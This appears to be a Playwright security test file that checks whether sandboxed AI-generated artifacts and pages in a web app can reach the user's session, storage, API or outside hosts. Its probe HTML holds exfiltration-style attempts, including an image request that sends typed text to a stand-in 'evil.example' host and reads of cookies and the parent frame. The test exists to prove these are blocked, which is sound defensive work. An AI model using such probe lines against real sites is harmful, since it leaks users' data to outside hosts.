import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { createServer } from "node:net";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import path from "node:path";
import { after, test } from "node:test";
import { chromiumMissing, mustRun } from "./require-env.js";

// S5 (P0-5) — proof in a real Chromium, not only by headers: an artifact's code (and a classic page's) cannot read the
// session cookie, the app's localStorage, window.parent, call /api with the session, load a CDN script or an outside
// picture, post a form or move the app's window. With PAGES_ORIGIN (S2) the same, on another host. And the documented
// limit: a sandboxed frame can still change its OWN address (location = …) — no CSP stops that
// (https://www.w3.org/TR/CSP3/ has no navigation directive; navigate-to was dropped) — so nothing secret or of the
// account is ever put into an artifact (checked on the bytes served). LOCAL DATA: a fresh DATA_DIR.
const require = createRequire(import.meta.url);
let chromium: { launch(o: Record<string, unknown>): Promise<any> } | null = null;
try { chromium = (require("playwright") as { chromium: typeof chromium }).chromium; } catch { /* no browser */ }

const port = await new Promise<number>((resolve) => { const s = createServer(); s.listen(0, "127.0.0.1", () => { const p = (s.address() as { port: number }).port; s.close(() => resolve(p)); }); });
const APP = `http://127.0.0.1:${port}`, PAGES = `http://localhost:${port}`;
process.env.DATA_DIR = mkdtempSync(path.join(tmpdir(), "sklubot-s5-"));
process.env.SESSION_SECRET = "test-secret-test-secret-test-secret";
process.env.NO_SCHEDULER = "1";
process.env.COMPUTER = "browser";
process.env.OPEN_SIGNUP = "1";
process.env.EMAIL_VERIFICATION = "0";
process.env.PUBLIC_URL = APP;
process.env.DEFAULT_MODEL = "demo:demo";
process.env.PAGE_CHECK = "0";
delete process.env.PAGES_ORIGIN;
delete process.env.HOSTED_MODE;

const { serve } = await import("@hono/node-server");
const { Hono } = await import("hono");
const { api, site } = await import("../src/routes.js");
const { bots, users, pages } = await import("../src/store.js");
const { pageTools } = await import("../src/agent/pagetools.js");
const { appCsp, securityHeaders } = await import("../src/hardening.js");
const { pagesHostGuard, pagesOrigin } = await import("../src/pagesorigin.js");

// The real composition of index.ts (guard, security headers, /api, the pages), plus the app's own frame of an artifact
// (the same iframe attributes as web/src/components/ArtifactPanel.tsx and PagePreview.tsx), with no script of its own.
const app = new Hono();
app.use("*", pagesHostGuard);
app.use("*", (c, next) => securityHeaders(appCsp([], { pages: pagesOrigin() }))(c, next));
app.route("/api", api);
app.route("/", site);
app.get("/__host", (c) => c.html(`<!doctype html><html lang="en"><body><iframe id="art" src="${String(c.req.query("src")).replace(/"/g, "")}" sandbox="${c.req.query("sandbox") === "page" ? "allow-scripts allow-popups" : "allow-scripts allow-forms"}" referrerpolicy="no-referrer" width="800" height="600"></iframe><p id="app-secret">APP-ONLY</p></body></html>`));
const server = serve({ fetch: app.fetch, port, hostname: "127.0.0.1" });
after(() => server.close());

// The attempts, written by the artifact into its own page (the test reads them through Playwright, which may look into
// any frame). Every outside address points at hosts the test intercepts, so nothing leaves the machine.
let sessionValue = "";
const PROBE = `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>probe</title></head><body><pre id="out">running</pre>
<form id="f" method="post" action="/api/bots"><input name="x" value="1"></form><button id="go" type="button">go</button>
<script>
const out = {}; const done = () => { document.getElementById("out").textContent = JSON.stringify(out); };
const tryIt = (k, fn) => { try { out[k] = String(fn()); } catch (e) { out[k] = "blocked:" + e.name; } };
tryIt("cookie", () => document.cookie);
tryIt("localStorage", () => { localStorage.setItem("k", "v"); return localStorage.getItem("sklubot.theme") ?? "readable"; });
tryIt("parent", () => parent.document.getElementById("app-secret").textContent);
tryIt("top", () => { top.location.href = "/api/me"; return "moved"; });
tryIt("open", () => window.open("/api/me") === null ? "null" : "opened");
const loads = [
  new Promise((r) => fetch("/api/me", { credentials: "include" }).then((x) => x.text().then((t) => r("fetched:" + x.status + ":" + t.slice(0, 80))), (e) => r("blocked:" + e.name))).then((v) => out.fetchApi = v),
  new Promise((r) => { const s = document.createElement("script"); s.src = "https://cdn.jsdelivr.net/npm/left-pad@1.3.0/index.js"; s.onload = () => r("loaded"); s.onerror = () => r("blocked"); document.head.append(s); }).then((v) => out.cdnScript = v),
  new Promise((r) => { const i = new Image(); i.onload = () => r("loaded"); i.onerror = () => r("blocked"); i.src = "https://evil.example/leak.png?typed=" + encodeURIComponent("secret typed text"); }).then((v) => out.outsideImage = v),
  new Promise((r) => { const s = document.createElement("script"); s.src = "/runtime/mermaid@12.3.0/mermaid.min.js"; s.onload = () => r(typeof window.mermaid === "object" ? "loaded" : "no-global"); s.onerror = () => r("blocked"); document.head.append(s); }).then((v) => out.runtimeMermaid = v),
];
document.addEventListener("securitypolicyviolation", (e) => { (out.violations ??= []).push(e.effectiveDirective); });
tryIt("form", () => { document.getElementById("f").submit(); return "submitted"; });
document.getElementById("go").onclick = () => { out.popup = window.open("/api/pages") ? "opened" : "null"; done(); };
Promise.all(loads).then(done);
</script></body></html>`;

test("S5: in Chromium, an artifact's code reaches nothing of the app or of the account (same origin and with PAGES_ORIGIN)", { skip: mustRun("browser", !chromium ? "Playwright is not installed" : chromiumMissing()) }, async () => {
  const signup = await api.request("/auth/signup", { method: "POST", headers: { "content-type": "application/json", origin: APP, host: `127.0.0.1:${port}` }, body: JSON.stringify({ email: "owner@example.com", name: "Owner", password: "mot-de-passe-test", acceptTerms: true }) });
  assert.equal(signup.status, 200, await signup.clone().text());
  const session = signup.headers.get("set-cookie")!.split(";")[0].split("=")[1];
  sessionValue = session;
  const user = users.byEmail("owner@example.com")!;
  const bot = bots.list(user.id).find((b) => b.kind === "agent")!;
  const ctx = { bot, user, depth: 0, signal: AbortSignal.timeout(20_000) } as never;
  const made = await pageTools.find((t) => t.spec.name === "artifact_create")!.run({ title: "Probe", html: PROBE }, ctx);
  assert.equal(made.isError, undefined, String(made.content));
  const art = pages.list(user.id, APP).find((p) => p.title === "Probe")!;
  const legacy = await pageTools.find((t) => t.spec.name === "page_publish")!.run({ name: "probe-page", title: "Probe page", html: PROBE, visibility: "link" }, ctx);
  assert.equal(legacy.isError, undefined, String(legacy.content));
  const classic = pages.list(user.id, APP).find((p) => p.title === "Probe page")!;

  const browser = await chromium!.launch({ headless: true, args: ["--disable-dev-shm-usage"] });
  try {
    for (const mode of ["same origin", "PAGES_ORIGIN"] as const) {
      if (mode === "PAGES_ORIGIN") process.env.PAGES_ORIGIN = PAGES; else delete process.env.PAGES_ORIGIN;
      const context = await browser.newContext();
      await context.addCookies([{ name: "sklubot_session", value: session, url: APP, httpOnly: true, sameSite: "Lax" }]);
      await context.addInitScript(() => { try { if (location.pathname === "/__host") localStorage.setItem("sklubot.theme", "APP-LOCAL-SECRET"); } catch { /* sandboxed */ } });
      const outside: string[] = [];
      const withCookie: string[] = [];
      await context.route(/^https:\/\//, (route: any) => { outside.push(route.request().url()); return route.fulfill({ status: 200, contentType: "text/javascript", body: "window.leaked = true" }); });
      // The browser sends the (SameSite=Lax) cookie on a page's popup, a top-level navigation: those must be refused (S4,
      // navguard.ts). Any other request of the artifact or page carrying it is a failure.
      const refusedPopups: string[] = [];
      context.on("response", async (res: any) => {
        const r = res.request();
        const h = await r.allHeaders().catch(() => ({}));
        if (!String(h.cookie ?? "").includes(session) || /^\/(__host|p\/[^/]+)$/.test(new URL(r.url()).pathname)) return;
        const body = r.isNavigationRequest() ? await res.text().catch(() => "") : "";
        // A popup to /api: refused (403), or /api/me answering as for a visitor (no account in it).
        if (r.isNavigationRequest() && r.resourceType() === "document" && new URL(r.url()).pathname.startsWith("/api/") && (res.status() === 403 || !body.includes("owner@example.com"))) refusedPopups.push(`${new URL(r.url()).pathname} ${res.status()}`);
        else withCookie.push(`${r.url()} → ${res.status()}`);
      });
      const run = async (src: string, sandbox: "artifact" | "page") => {
        const page = await context.newPage();
        await page.goto(`${APP}/__host?sandbox=${sandbox}&src=${encodeURIComponent(src)}`);
        const frame = await (await page.waitForSelector("#art")).contentFrame();
        await frame.waitForFunction(() => document.getElementById("out")?.textContent !== "running", null, { timeout: 30_000 });
        const popup = sandbox === "page" ? context.waitForEvent("page", { timeout: 10_000 }).catch(() => null) : null;
        await frame.click("#go");
        const pop = popup ? await popup : null;
        const popupText = pop ? await pop.waitForLoadState().then(() => pop.textContent("body")).catch(() => "") : "";
        const result = JSON.parse(String(await frame.textContent("#out")));
        await page.close();
        return { result, popupText, frameUrl: frame.url() };
      };
      // The artifact (private: opened through the app host, which sends the owner to its signed address).
      const a = await run(`${APP}/p/${art.token}`, "artifact");
      const where = `${mode}: artifact`;
      if (mode === "PAGES_ORIGIN") assert.match(a.frameUrl, new RegExp(`^${PAGES}/p/${art.token}/s/`), `${where} runs on the pages host`);
      assert.match(a.result.cookie, /^blocked:SecurityError$|^$/, `${where} cookie: ${a.result.cookie}`);
      assert.match(a.result.localStorage, /^blocked:SecurityError$/, `${where} localStorage`);
      assert.match(a.result.parent, /^blocked:SecurityError$/, `${where} parent`);
      assert.match(a.result.top, /^blocked:/, `${where} top navigation`);
      assert.equal(a.result.open, "null", `${where} popups`);
      assert.match(a.result.fetchApi, /^blocked:TypeError$/, `${where} fetch /api: ${a.result.fetchApi}`);
      assert.equal(a.result.cdnScript, "blocked", `${where} CDN`);
      assert.equal(a.result.outsideImage, "blocked", `${where} outside picture`);
      assert.equal(a.result.runtimeMermaid, "loaded", `${where} Sklubot's own Mermaid`);
      assert.ok(a.result.violations.includes("form-action"), `${where} form: ${JSON.stringify(a.result)}`);
      // A classic page (link): strict policy too; its popup to /api is refused even though the browser sends the cookie.
      const p = await run(`${APP}/p/${classic.token}`, "page");
      const pw = `${mode}: page`;
      assert.match(p.result.cookie, /^blocked:SecurityError$|^$/, pw);
      assert.match(p.result.localStorage, /^blocked:SecurityError$/, pw);
      assert.match(p.result.parent, /^blocked:SecurityError$/, pw);
      assert.match(p.result.fetchApi, /^blocked:TypeError$|^fetched:401:/, `${pw} fetch /api answers nothing of the account: ${p.result.fetchApi}`);
      assert.equal(p.result.cdnScript, "blocked", `${pw} jsDelivr`);
      assert.equal(p.result.outsideImage, "blocked", `${pw} outside picture`);
      assert.doesNotMatch(p.popupText ?? "", /owner@example\.com|"pages"/, `${pw} the popup gets no account data: ${p.popupText}`);
      assert.deepEqual(outside, [], `${mode}: no request left for an outside host`);
      assert.deepEqual(withCookie, [], `${mode}: the session cookie went with no request of the artifact or page (popups excepted, refused)`);
      assert.ok(refusedPopups.length >= 1 || mode === "PAGES_ORIGIN", `${mode}: the classic page's popups to /api were refused: ${refusedPopups.join(", ")}`);
      await context.close();
    }
  } finally { await browser.close(); delete process.env.PAGES_ORIGIN; }
});

// Uses the account and the « Probe » artifact made by the Chromium test above: skipped with it.
test("S5: navigation leak (documented limit): an artifact may change its own address, so nothing of the account is ever in it", { skip: mustRun("browser", !chromium ? "Playwright is not installed" : chromiumMissing()) }, async () => {
  const user = users.byEmail("owner@example.com")!;
  const art = pages.list(user.id, APP).find((p) => p.title === "Probe")!;
  const owner = await site.request(`/p/${art.token}`, { headers: { host: `127.0.0.1:${port}`, cookie: "" } });
  assert.equal(owner.status, 404, "no session, no artifact");
  // The bytes served to the artifact's frame: its own HTML only — no e-mail, name, session, token or key of the account.
  const cookie = `sklubot_session=${sessionValue}`;
  const first = await site.request(`/p/${art.token}`, { headers: { host: `127.0.0.1:${port}`, cookie } });
  // Without files a private artifact is served at once to its owner; with files, at its signed address.
  const body = first.status === 302 ? await (await site.request(first.headers.get("location")!, { headers: { host: `127.0.0.1:${port}` } })).text() : await first.text();
  for (const secret of ["owner@example.com", "Owner", cookie.split("=")[1], process.env.SESSION_SECRET!, user.id]) assert.ok(!body.includes(secret), `the artifact's bytes hold no ${secret.slice(0, 6)}…`);
  assert.equal(body, PROBE, "exactly the artifact's own HTML");
});
